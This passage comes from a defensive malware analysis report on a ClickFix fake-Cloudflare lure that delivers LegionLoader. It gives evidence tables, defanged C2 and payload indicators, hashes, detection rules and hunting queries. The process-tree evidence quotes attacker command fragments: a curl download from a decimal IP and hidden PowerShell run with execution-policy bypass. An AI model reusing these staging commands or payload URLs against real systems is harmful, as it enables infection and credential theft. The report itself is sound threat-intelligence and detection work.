![EVD-03 ClickFix Fake Cloudflare Lure](writeups/clickfix-framextv-legionloader/screenshots/EVD-03_clickfix_fake_cloudflare_lure_annotated.png)
- **Original Source:** Interactive Chrome capture on `8v1mow.otakumediaconsult[.]bond/?nIShKtsfcU63S` (`03_after_click2_center.png`).
- **Timestamps:** `2026-12-19 10:33:21 UTC` (`17:33:21 UTC+7`).
- **Highlighted Fields:** Spoofed Cloudflare verification UI, fake Ray ID (`v13mjcggvch28y8o`), and social engineering prompt coinciding with silent 222-byte clipboard write (`clipboard_captured.txt`).
- **What It Proves:** The TDS chain culminates in an active ClickFix lure masquerading as Cloudflare to induce `Win+R` command execution.
- **What It Does NOT Prove:** Does not prove victim execution on the host; execution is proven by `EVD-04` and `EVD-05`.

#### `EVD-04` — Stage-2 PowerShell WPF Decoy Window (`CloudTrust Auth`)
![EVD-04 Run-1 CloudTrust Auth WPF Decoy](writeups/clickfix-framextv-legionloader/screenshots/EVD-04_run1_cloudtrust_wpf_decoy_annotated.png)
- **Original Source:** Isolated Run-1 FLARE-VM interactive desktop capture (`T12_post_gui.png`).
- **Timestamps:** `2026-12-19 11:09:22 UTC` (`18:09:22 UTC+7`).
- **Highlighted Fields:** Dark-mode WPF dialog titled `CloudTrust Auth`, Cloudflare branding, orange `#F38020` progress bar driven by `DispatcherTimer` while the PowerShell console is hidden (`ShowWindow(0)`).
- **What It Proves:** Stage-2 actively renders a post-execution GUI decoy to reassure the victim while silently compiling `KF4771` and fetching Stage-3 (`trjtr.bba`) in the background.
- **What It Does NOT Prove:** Does not prove Stage-6 execution; Stage-5 later aborted on VMware detection (`EVD-07`).

### Primary Telemetry & Reverse Engineering Evidence Register (`EVD-05` – `EVD-12`)

| ID | Original Source | Timestamp (UTC / UTC+7) | Highlighted Fields | What It Proves | What It Does NOT Prove |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **`EVD-05`** | `evtx/run1/Sysmon_Operational.evtx` (EID 1, 11) + `Security.evtx` (4688) | `11:09:19Z` (`18:09:19+7`) | `cmd.exe` (4396) -> `curl.exe` (6452, 472) `1578783670/58,59` -> `powershell.exe` (644) `-w h -nop -ep bypass -File J68.ps1` | Complete Stage-1 process tree, decimal IP staging, and `%TEMP%` drops. | Does not expose decoded in-memory Stage-2 script logic. |
| **`EVD-06`** | `evtx/run1/PowerShell_Operational.evtx` (EID 4104) | `11:09:21Z` (`18:09:21+7`) | `function Oaiajfwnvn()`, `CloudTrust Auth`, `trjtr.bba`, AES-256 key `ugb+FsJPyDL...` | Proves EID 4104 defeats Stage-1 nibble obfuscation & `CreateDelegate`. | Does not prove whether Stage-3 executed successfully after `CreateThread`. |
| **`EVD-07`** | `procmon/run1_procmon.csv` + `disk_triage/run1/registry/SYSTEM` (BAM) | `11:09:27Z–11:09:35Z` (`18:09:27–35+7`) | PID `644` `RegQueryValue` `HKLM\...\PCI\VEN_15AD&DEV_0405...\HardwareID` -> `Process Exit: 0`; BAM `cmd.exe` `11:09:35 UTC` | Proves Stage-5 detected VMware SVGA and aborted cleanly before C2. | Does not capture Stage-6 runtime behavior (required Run-2). |
| **`EVD-08`** | `memory/run1_clickfix_post_detonation.vmem.zst` (Volatility 3 `windows.psscan`) | `11:09:26Z` (`18:09:26+7`) | Terminated `csc.exe` (PID `996`, PPID `644`, `0x898ede374080`) & `cvtres.exe` (PID `6480`, PPID `996`) | Independently recovers ephemeral `Add-Type` compiler processes from RAM. | Does not contain `0vuvzfdl.dll` source code (recovered via `EVD-06`). |
| **`EVD-09`** | `network/run2_legionloader_beacon_http_post.txt` + `s6_dynamic.pcapng` + Run-2 Sysmon EID 22 | `11:25:15Z–11:25:17Z` (`18:25:15–17+7`) | DNS `goldeneggnovato[.]com`, WinHTTP JA3 `a0e9f5d64349fb13191bc781f81f42e1`, `POST /nfront.php`, Vivaldi 5.3 UA, 188-B Base64 body | Proves live C2 beaconing of unpacked Stage-6 LegionLoader. | Does not show live C2 server response (intercepted by FakeNet-NG). |
| **`EVD-10`** | Unpacked Stage-3/4/5 binaries + `re_unpack_all_stages.py` | Static RE (`2026-12-19`) | XTEA key `dc1e54cc...`, Stage-4 `jmp rdx` `0x14004cb70`, Stage-5 `CALG_AES_256` (`0x6610`) + byte reversal | Deterministically links Stage-3 (`trjtr.bba`) byte-for-byte to Stage-6 PE64. | Static unpacking alone does not prove runtime execution order (proven by Run-1/2). |
| **`EVD-11`** | `stage6_final_malware.exe` disassembly (`0x140037ca0`, `0x140038420`, `0x140076c50`) + `re_stage6_decryptor.py` | Static RE (`2026-12-19`) | Refutes `capa` HC-128 FP (SHA-256 `0x1400771c0`); RC4 key `0x140076490` decrypts live beacon to exact JSON; 20 config strings decrypted | Proves exact C2 protocol, RC4 plaintext telemetry, `nback.php`, and masqueraded `.png` names. | Does not prove `nback.php` or `.png` drops executed in lab. |
| **`EVD-12`** | `stage7_chrome_abe_shellcode.bin` (`0x140073c40`, Feistel `0x140038300`) | Static RE (`2026-12-19`) | SHA-256 `c318d3e2...`, `APPB`, `app_bound_encrypted_key`, COM IID `{1BF5208B-295F-4992-B5F4-3A9BB6494838}`, `\\.\pipe\`, `D:(A;;GA;;;WD)` | Proves embedded Chrome App-Bound Encryption bypass capability inside LegionLoader. | Does not prove live Chrome cookie theft occurred during Run-2 containment. |

---

## G. Indicators (Atomic & Computed Model)

Full machine-readable register: [atomic_and_computed_iocs.csv](writeups/clickfix-framextv-legionloader/atomic_and_computed_iocs.csv) (`42` verified indicators). Shared CDN infrastructure (Cloudflare, Amazon CloudFront) is explicitly labeled to prevent improper IP-only blocking.

### Atomic Indicators (Key High- & Medium-Confidence Observables)

| Value (Defanged) | Type | Associated Component | Source | First Observed (UTC) | Confidence | Evidence Ref | False-Positive Considerations |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| `goldeneggnovato[.]com` | Domain | Stage-6 LegionLoader C2 | Observed (Run-2 & Config) | `2026-12-19 11:25:16` | **High** | `EVD-09`/`EVD-11` | Dedicated C2 domain; near-zero FP. |
| `45.155.69[.]216` | IPv4 | Active A record for `goldeneggnovato[.]com` (`NL-PSB-HOSTING`) | Passive DNS (TI) | `2026-12-19 11:25:16` | **High** | `EVD-09` | Unproxied VPS; verify current DNS before permanent block. |
| `94.26.83[.]182` | IPv4 | Stage-1 & Stage-3 Payload Server (Decimal `1578783670`, AS207043) | Observed (Clipboard/Run-1) | `2026-12-19 11:09:19` | **High** | `EVD-05`/`EVD-07` | Dedicated staging IP; low FP. |
| `8v1mow.otakumediaconsult[.]bond` | FQDN | ClickFix Fake Cloudflare Lure | Observed (Phase-2) | `2026-12-19 10:33:21` | **High** | `EVD-03` | Single-purpose ClickFix lure; near-zero FP. |
| `mangatrafficpro[.]pics` | Domain | ClickFix JS XOR TDS Redirector | Observed (Phase-2) | `2026-12-19 10:33:20` | **High** | `EVD-02` | XOR redirector; near-zero FP. |
| `tcliktrc[.]online` | Domain | Malvertising HTTP 307 Tracker | Observed (Phase-2) | `2026-12-19 10:33:20` | **High** | `EVD-02` | Malvertising tracker; low FP. |
| `framextv[.]app` | Domain | Initial Streaming Entry Site | Observed (Phase-2) | `2026-12-19 10:33:01` | **High** | `EVD-01` | Pirate streaming site registered `2026-12-18`. |
| `d7oc8z3lu6svo.cloudfront[.]net` | FQDN | Ad-Maven Popunder TDS CDN | Observed (Phase-2) | `2026-12-19 10:33:03` | Medium | `EVD-01` | **Shared CloudFront/Ad-Tech CDN**; monitor with `lzcod=1736074/1736075`. |
| `104.21.43[.]247`, `172.67.190[.]168` | IPv4 | Cloudflare Proxy for `framextv[.]app` | Observed (Phase-2) | `2026-12-19 10:33:01` | Low (Shared) | `phase2_dns_whois.txt` | **SHARED CLOUDFLARE CDN — DO NOT BLOCK BY IP.** |
| `51.79.84[.]18`, `57.129.186[.]224` | IPv4 | `edge1`/`edge2.framextv[.]app` OVH VPS | Passive CT/DNS (TI) | `2026-12-19 10:20:00` | Medium | `phase2_ip_whois.txt` | Shared OVH VPS range; may reassign over time. |
| `https://goldeneggnovato[.]com/nfront.php` & `/nback.php` | URL | Stage-6 Primary & Secondary C2 Endpoints | Observed / Decrypted Config | `2026-12-19 11:25:16` | **High** | `EVD-09`/`EVD-11` | Zero FP. |
| `http://94.26.83[.]182/yrjrs/trjtr.bba` | URL | Stage-3 Encrypted Shellcode Blob | Observed (Stage-2/Run-1) | `2026-12-19 11:09:27` | **High** | `EVD-06` | Zero FP. |
| `... Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68` | User-Agent | Hardcoded Stage-6 WinHTTP UA | Observed (Run-2 & Config) | `2026-12-19 11:25:16` | **High** | `EVD-09`/`EVD-11` | Outdated June 2022 UA; zero FP when paired with `/nfront.php` or WinHTTP JA3. |
| `Svie24xHm5.png`, `jaw9Bytr4W.png` | Filename | Stage-6 Decrypted Masqueraded Filenames | Observed (Decrypted Config) | `2026-12-19 11:45:00` | **High** | `EVD-11` | Campaign-specific random names; zero FP. |
| `TCP/80`, `TCP/443` | Ports | Payload Staging & C2 | Observed (Run-1 & Run-2) | `2026-12-19 11:09:27` | Low | `EVD-07`/`EVD-09` | Standard web ports; contextual only. |

### Computed Indicators (Verified Hashes, PE Imphash & TLS JA3)

| Value | Type | Associated Component | Source | Confidence | Evidence Ref | False-Positive Considerations |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| `e5b1eb9c0ecbf7dad633118e38eb6b4c48304e1cb8228d3f43ae9e38eb358f16` | SHA256 | `tak.txt` (49 B; MD5 `9bd8513d1b979829585ac3c0a4df31a4`) | Extracted Sample | **High** | `SHA256SUMS.txt` | Zero FP. |
| `bc9b92728a4afc61360c2b36eef1b04c003ddd4f7ebe2020ba77ee4feac1c9b6` | SHA256 | `J68.ps1` (592,016 B; MD5 `e3c85903c4655417db048bc84224de48`) | Extracted Sample | **High** | `SHA256SUMS.txt` | Polymorphic per campaign; use YARA for durability. |
| `4a74a0bac6425b478b41dbc7c51cc3a2771622b5cd974619624e4663306806ec` | SHA256 | `stage2_decoded.ps1` (24,844 B; MD5 `eb4f983b04c18b02f20e81aade2bbd04`) | Decoded / EID 4104 | **High** | `EVD-06` | Zero FP. |
| `477e29c0b40f67150fd75711c3d652d07f4f11f0bba7577fee609072cfa4d02b` | SHA256 | `trjtr.bba` (8,327,792 B; MD5 `e7e401501709531fc02355c8932f0a79`) | Extracted Sample | **High** | `SHA256SUMS.txt` | Zero FP. |
| `ce83e829305055ae763a68a3c67efd3b6ffd091fd4900b927b60853bf9dc8c78` | SHA256 | `stage3_decrypted.bin` (8,327,760 B; MD5 `11314b5d5ca4d22a06705a7151c3a5d2`) | Unpacked Static | **High** | `EVD-10` | Zero FP. |
| `fd0590cd5e1c3b206e93e739c258dd7bcd5a9606f2bce958d67e586c46d9111d` | SHA256 | `stage4_unpacked.exe` (8,324,096 B; MD5 `0b17706063643e753ef107f5aec4ab74`; SHA1 `13fb017bbe3c2987b0a7f3bc14b7615d7041046d`) | Unpacked Static | **High** | `EVD-10` | Zero FP. |
| `791251b8bef78a001e6f932df4ccc24b` | PE Imphash | `stage4_unpacked.exe` (MinGW-w64 Crypter) | `pefile.get_imphash` | Medium | `EVD-10` | May collide with benign MinGW Threadpool binaries; pair with YARA. |
| `b4019f735ab09c50ed1f6d9998bd5c4b41700bd9cd19e168efc35c56a0b0943b` | SHA256 | `stage5_rdx_0x24b85d60000_entryOff_0x0.bin` (569,344 B; MD5 `ab7d24c7907a6aa7ae997372cb4968a9`) | Debugger Memory Dump | **High** | `EVD-10` | Zero FP. |
| `63256d30bae07111b89ce4f97479f39ead4cb7911cd0ff836b770f247f33ec07` | SHA256 | `stage6_final_malware.exe` (500,736 B; MD5 `bd425a2766a72c154303deee2453c29f`; SHA1 `d3677b5a75c0ca3c4a2046601712ff8bf134626a`) | Unpacked & Detonated | **High** | `EVD-09`/`EVD-11` | Zero FP. |
| `0d510bb2bec6e3064190bb36b9ec0ba7` | PE Imphash | `stage6_final_malware.exe` (LegionLoader PE64) | `pefile.get_imphash` | **High** | `EVD-11` | Very low FP (296-import KERNEL32 stub). |
| `c318d3e2460fe620db1b618a50067336ec5af3657f3e15fe6b07654cfaed236d` | SHA256 | `stage7_chrome_abe_shellcode.bin` (6,640 B; MD5 `f948adaa54e4625da176626cb45003c1`; SHA1 `8d163813fbfdd040a78ac9abf9f35a8ffbadbc45`) | Static Feistel Decrypt | **High** | `EVD-12` | Zero FP. |
| `a0e9f5d64349fb13191bc781f81f42e1` | **JA3** | Stage-6 WinHTTP TLS ClientHello (`goldeneggnovato[.]com`) | `s6_dynamic.pcapng` | Medium (Contextual) | `EVD-09` | **HIGH FP ALONE** (standard Win10 Schannel WinHTTP JA3); **HIGH-FIDELITY** when paired with Chromium/Vivaldi UA mismatch. |

---

## H. Detections

All rules below are **newly developed custom rules** (`Origin: Newly Developed`, clearly distinguished from public rulesets). No rule is claimed effective without documenting its exact verification status.

### 1. Network Detections (Proposed Suricata 7 / Snort 3)
- **Artifact:** [suricata_snort_clickfix_legionloader.rules](writeups/clickfix-framextv-legionloader/suricata_snort_clickfix_legionloader.rules)
- **Origin & Validation Status:** **Newly Developed / Proposed (`sid:900121901`–`900121910`) — Syntax Reviewed, NOT Live-Tested on a Suricata/Snort Engine** (neither `suricata` nor `snort` is installed on this analyst host; test in staging IDS against `phase2_real_chrome.pcapng`, `run1_dynamic.pcapng`, and `s6_dynamic.pcapng` prior to blocking).
- **Coverage:**
  - `900121901`: HTTP `GET` to `94.26.83[.]182` (`/58?`, `/59?`, `/yrjrs/trjtr.bba`).
  - `900121902` & Snort 3 `900121910`: HTTP `POST` `/nfront.php` or `/nback.php` with hardcoded `Vivaldi/5.3.2679.68` UA (requires TLS inspection).
  - `900121903`: DNS query for `goldeneggnovato[.]com`.
  - `900121904`: TLS SNI `goldeneggnovato[.]com` combined with Windows WinHTTP JA3 `a0e9f5d64349fb13191bc781f81f42e1`.
  - `900121905`–`900121906`: TLS SNI for ClickFix lure (`otakumediaconsult[.]bond`) and XOR TDS (`mangatrafficpro[.]pics`).

### 2. Sigma Rules
- **Artifact:** [sigma_clickfix_legionloader_v11.yml](detections/sigma/win_clickfix_legionloader_pack.yml)

| Rule Name | UUID | Log Source | ATT&CK | Required Telemetry | Validation Status |
| :--- | :--- | :--- | :--- | :--- | :--- |
| ClickFix Obfuscated CMD Curl Staging with Decimal IP | `7a9f2d41-6b3e-4c88-9c12-118202612191` | `process_creation` | `T1059.003`, `T1204.004`, `T1027.010`, `T1105` | Sysmon 1 / Sec 4688 (CmdLine) | Logic-verified against Run-1 EVTX (PIDs `4396`, `6452`, `472`); not prod-deployed |
| ClickFix PowerShell Dictionary Nibble Loader or WPF Decoy | `9c4e1b08-3d7a-4f22-8e45-228202612192` | `ps_script` | `T1059.001`, `T1027.010`, `T1620` | PowerShell EID `4104` | Logic-verified against Run-1 EID 4104 decoded Stage-2; not prod-deployed |
| PowerShell Hidden Bypass Spawning C# Compiler (`csc.exe`) | `4b2a9e77-8f11-4a09-a103-338202612193` | `process_creation` | `T1027.004`, `T1564.003`, `T1059.001` | Sysmon 1 / EDR ParentCmdLine | Logic-verified against Run-1 (PPID `644` -> PID `996`); tune RMM scripts |
| LegionLoader Hardcoded Vivaldi UA and `/nfront.php` C2 | `2e8c5f14-1a9d-4d61-b877-448202612194` | `proxy` | `T1071.001`, `T1573.001` | TLS-inspecting SWG/Proxy | Logic-verified against Run-2 FakeNet capture; not prod-deployed |
| LegionLoader Stage-7 Masqueraded PNG Artifacts (`experimental`) | `6d3f8a92-4c1b-4e05-9f44-558202612195` | `file_event` | `T1555.003`, `T1036.005` | Sysmon EID `11` | Experimental (static config only; not triggered dynamically in lab) |

### 3. YARA Signatures (Live-Tested 7/7 True Positives, 0 False Positives)
- **Artifact:** [yara_clickfix_legionloader_v11.yar](detections/yara/clickfix_legionloader_v11.yar)
- **Live Validation Results (`/usr/bin/yara` across all 10 captured/unpacked artifacts + `/bin/ls` benign control):**

| YARA Rule Name (Newly Developed) | Target Artifact | Live `yara` CLI Result | False-Positive Notes |
| :--- | :--- | :--- | :--- |
| `ClickFix_Stage1_DictionaryNibble_PowerShell` | `J68.ps1` | **MATCH** (0 FP) | Requires `CreateDelegate([Func[string, scriptblock]])` + nibble bit-shifts. |
| `ClickFix_Stage2_CloudTrust_WPF_Decoy_ShellcodeLoader` | `stage2_decoded.ps1` & deobfuscated | **MATCH** (0 FP) | Combines `#F38020` WPF XAML + AES-CBC + `VirtualAlloc`/`CreateThread`. |
| `ClickFix_Stage3_XTEA_PIC_ReflectiveLoader` | `stage3_decrypted.bin` | **MATCH** (0 FP) | Exact delta-PC prologue at offset 0 + CRC32 poly + XTEA delta/rounds. |
| `ClickFix_Stage4_Threadpool_StateMachine_Crypter` | `stage4_unpacked.exe` | **MATCH** (0 FP) | PE + MinGW + Threadpool trio + aligned `jmp rdx` trampoline / spoofed metadata. |
| `ClickFix_Stage5_AntiVM_AES256_ByteReverse_Shellcode` | `stage5_rdx_0x24b85d60000_entryOff_0x0.bin` | **MATCH** (0 FP) | Exact stack-built `PLAINTEXTKEYBLOB` (`CALG_AES_256`) + loader prologue. |
| `Malware_LegionLoader_Satacom_Stage6_PE64` | `stage6_final_malware.exe` | **MATCH** (0 FP) | PE (300KB–1MB) + `Winhttp.H`/`Crypt32.H` + 5 specific KERNEL32 imports. |
| `Malware_LegionLoader_Stage7_ChromeABE_IElevator_Shellcode` | `stage7_chrome_abe_shellcode.bin` | **MATCH** (0 FP) | Non-PE (<64KB) + `APPB` + `app_bound_encrypted_key` + `\\.\pipe\` + `IElevator` IID. |
| *(Negative Controls)* | `tak.txt`, `trjtr.bba`, `/bin/ls` | **NO_MATCH** (0 FP) | Confirms specificity against non-target and benign binaries. |

---

## I. MITRE ATT&CK Presentation

### Validated ATT&CK Matrix Visualization (Observed Techniques Exclusively)
- **ATT&CK Navigator v4.5 JSON Layer (Confirmed Observed Only — 17 Techniques):** [clickfix_legionloader_attack_navigator_layer.json](writeups/clickfix-framextv-legionloader/clickfix_legionloader_attack_navigator_layer.json)

![MITRE ATT&CK Validated Observed Matrix](writeups/clickfix-framextv-legionloader/visuals/mitre_attack_matrix.png)

### Confirmed Observed Techniques (Included in Navigator JSON Layer)

| Technique ID | Technique Name | Tactic | Evidence Reference | Confidence |
| :--- | :--- | :--- | :--- | :--- |
| `T1189` | Drive-by Compromise | Initial Access | `EVD-01`, `EVD-02` | High |
| `T1204.004` | User Execution: Malicious Copy and Paste | Execution | `EVD-03`, `EVD-05` | High |
| `T1059.003` | Windows Command Shell | Execution | `EVD-05`, `EVD-07` | High |
| `T1059.001` | PowerShell | Execution | `EVD-05`, `EVD-06` | High |
| `T1027.010` | Command Obfuscation | Defense Evasion | `EVD-05`, `EVD-06` | High |
| `T1027.004` | Compile After Delivery | Defense Evasion | `EVD-07`, `EVD-08` | High |
| `T1027.001` | Binary Padding | Defense Evasion | `EVD-10` | High |
| `T1027.002` | Software Packing | Defense Evasion | `EVD-10` | High |
| `T1140` | Deobfuscate/Decode Files or Information | Defense Evasion | `EVD-06`, `EVD-10`, `EVD-11` | High |
| `T1620` | Reflective Code Loading | Defense Evasion | `EVD-06`, `EVD-10` | High |
| `T1564.003` | Hidden Window | Defense Evasion | `EVD-04`, `EVD-06` | High |
| `T1497.001` | System Checks (VMware SVGA Anti-VM) | Defense Evasion | `EVD-07` | High |
| `T1036.005` | Match Legitimate Name or Location | Defense Evasion | `EVD-03`, `EVD-04`, `EVD-10` | High |
| `T1082` | System Information Discovery | Discovery | `EVD-11` (Decrypted C2 JSON) | High |
| `T1105` | Ingress Tool Transfer | Command and Control | `EVD-05`, `EVD-07` | High |
| `T1071.001` | Application Layer Protocol: Web Protocols | Command and Control | `EVD-09` | High |
| `T1573.001` | Symmetric Cryptography (RC4) | Command and Control | `EVD-09`, `EVD-11` | High |

### Static-Only Capabilities (Explicitly Excluded from Confirmed Navigator Layer)
The following capabilities were verified in unpacked Stage-6/7 binaries (`FLOSS`/`capa`/disassembly) but **did not execute** under isolated containment: `T1547.001` (`RunOnce`), `T1562.001` (`AmsiScanBuffer`/`AmsiScanString`), `T1055.012` (`RuntimeBroker`/`explorer`/`ilasm`/`csc` hollowing), `T1555.003` (Stage-7 Chrome ABE `IElevator` bypass), `T1218.007` (`msiexec.exe /i`), `T1614.001` (`GetSystemDefaultUILanguage`).

---

## J. Detection & Hunting Recommendations

### Hunt 1: ClickFix `Win+R` / Obfuscated `cmd.exe` -> Decimal-IP `curl.exe` -> Hidden PowerShell
- **What to Hunt:** User-context `cmd.exe` chaining `set` + `call %` + `for /f`, OR `curl.exe` downloading into `%TEMP%` from 9–10 digit decimal IPv4 addresses.
- **Required Logs & Event IDs:** CrowdStrike `ProcessRollup2`; Sysmon EID `1` & `11`; Windows Security EID `4688` (with command lines).
- **Correlation Condition:** `curl.exe` with `-sLo`/`-Lo` and regex `\b[0-9]{9,10}/` followed within 60 seconds on the same host by `powershell.exe` containing `-w h` and `-ep bypass` targeting a `%TEMP%\*.ps1` file.
- **Expected False Positives:** Near-zero; rare legacy scripts using integer IPs.
- **CrowdStrike Falcon LogScale CQL:**
  ```text
  #event_simpleName=ProcessRollup2
  | ImageFileName=/\\(cmd|curl|powershell)\.exe$/i
  | ( (ImageFileName=/\\cmd\.exe$/i AND CommandLine=/set\s+.*call\s+%.*for\s+\/f/i)
      OR (ImageFileName=/\\curl\.exe$/i AND CommandLine=/-s?Lo\s+.*\\Temp\\.*\b\d{9,10}\//i)
      OR (ImageFileName=/\\powershell\.exe$/i AND ParentBaseFileName=/^cmd\.exe$/i AND CommandLine=/-w\s+h.*-ep\s+bypass.*-File\s+\S+\.ps1/i) )
  | table([@timestamp, ComputerName, UserName, ParentBaseFileName, ImageFileName, CommandLine])
  ```
- **Investigation Steps:** Inspect `%TEMP%` for `.txt`/`.ps1`/`<8char>.dll`, pull PowerShell EID `4104` for the matching `ProcessId`, check Chrome `History` (`visits`/`urls`) 5 minutes prior for `.bond`/`.pics`/`.online` redirects, and immediately isolate the host if non-virtualized.

### Hunt 2: PowerShell EID 4104 Deobfuscation & `Add-Type` (`csc.exe`) Shellcode Loading
- **What to Hunt:** Hidden PowerShell spawning `csc.exe` (`*.cmdline` in `%TEMP%`) or EID `4104` blocks containing `CreateDelegate([Func[string, scriptblock]])` or WPF `#F38020` + `VirtualAlloc`/`CreateThread`.
- **Required Logs & Event IDs:** `Microsoft-Windows-PowerShell/Operational` EID `4104`; Sysmon EID `1`, `3`, `11`.
- **Expected False Positives:** RMM/Intune deployment scripts using `Add-Type`; exclude signed Microsoft/vendor paths.
- **Splunk SPL:**
  ```spl
  index=powershell EventCode=4104
  ( (ScriptBlockText="*CreateDelegate([Func[string, scriptblock]])*" AND ScriptBlockText="*-shl*" AND ScriptBlockText="*-bor*")
    OR (ScriptBlockText="*PresentationFramework*" AND ScriptBlockText="*VirtualAlloc*" AND ScriptBlockText="*CreateThread*") )
  | stats count values(Path) by host, UserID, ScriptBlockId
  ```

### Hunt 3: LegionLoader C2 Beaconing & WinHTTP JA3 / Vivaldi User-Agent Mismatch
- **What to Hunt:** Outbound HTTPS `POST /nfront.php` or `/nback.php` with `Vivaldi/5.3.2679.68` UA, OR any TLS session exhibiting Windows 10 WinHTTP/Schannel JA3 (`a0e9f5d64349fb13191bc781f81f42e1`) while claiming a Chromium/Vivaldi HTTP User-Agent (real Chromium/Vivaldi uses BoringSSL, never Schannel).
- **Required Logs & Event IDs:** SWG/Proxy HTTP logs (TLS-inspected), Zeek `ssl.log`/`http.log`, CrowdStrike `DnsRequest` & `NetworkConnectIP4`, Sysmon EID `22`.
- **Elastic KQL:**
  ```kql
  (http.request.method: "POST" and url.path: ("*/nfront.php" or "*/nback.php") and user_agent.original: *"Vivaldi/5.3.2679.68"*)
  or dns.question.name: ("goldeneggnovato.com" or "*.otakumediaconsult.bond" or "mangatrafficpro.pics" or "tcliktrc.online")
  or destination.ip: ("45.155.69.216" or "94.26.83.182")
  ```
- **Investigation Steps:** Treat any hit as a confirmed bare-metal LegionLoader infection—revoke all active user browser sessions and OAuth/Entra/Okta tokens immediately (due to Stage-7 Chrome ABE master-key theft capability), audit `RunOnce` and `chrome.exe` cross-process access (Sysmon EID `10` / `17`), and reimage.

---

## K. Publication Quality Control Summary

A full item-by-item editorial verification against all 11 criteria in Phase 11.1 Section K is recorded in `QUALITY_CONTROL_AUDIT.md`. All checks passed: zero unsupported actor attribution, zero fabricated screenshots or outputs, zero speculative techniques in the confirmed ATT&CK Navigator JSON layer, honest testing status on every detection rule, explicit shared-CDN warnings, preserved original + UTC+7 normalized timestamps, and zero modifications to any pre-existing report or artifact directory.
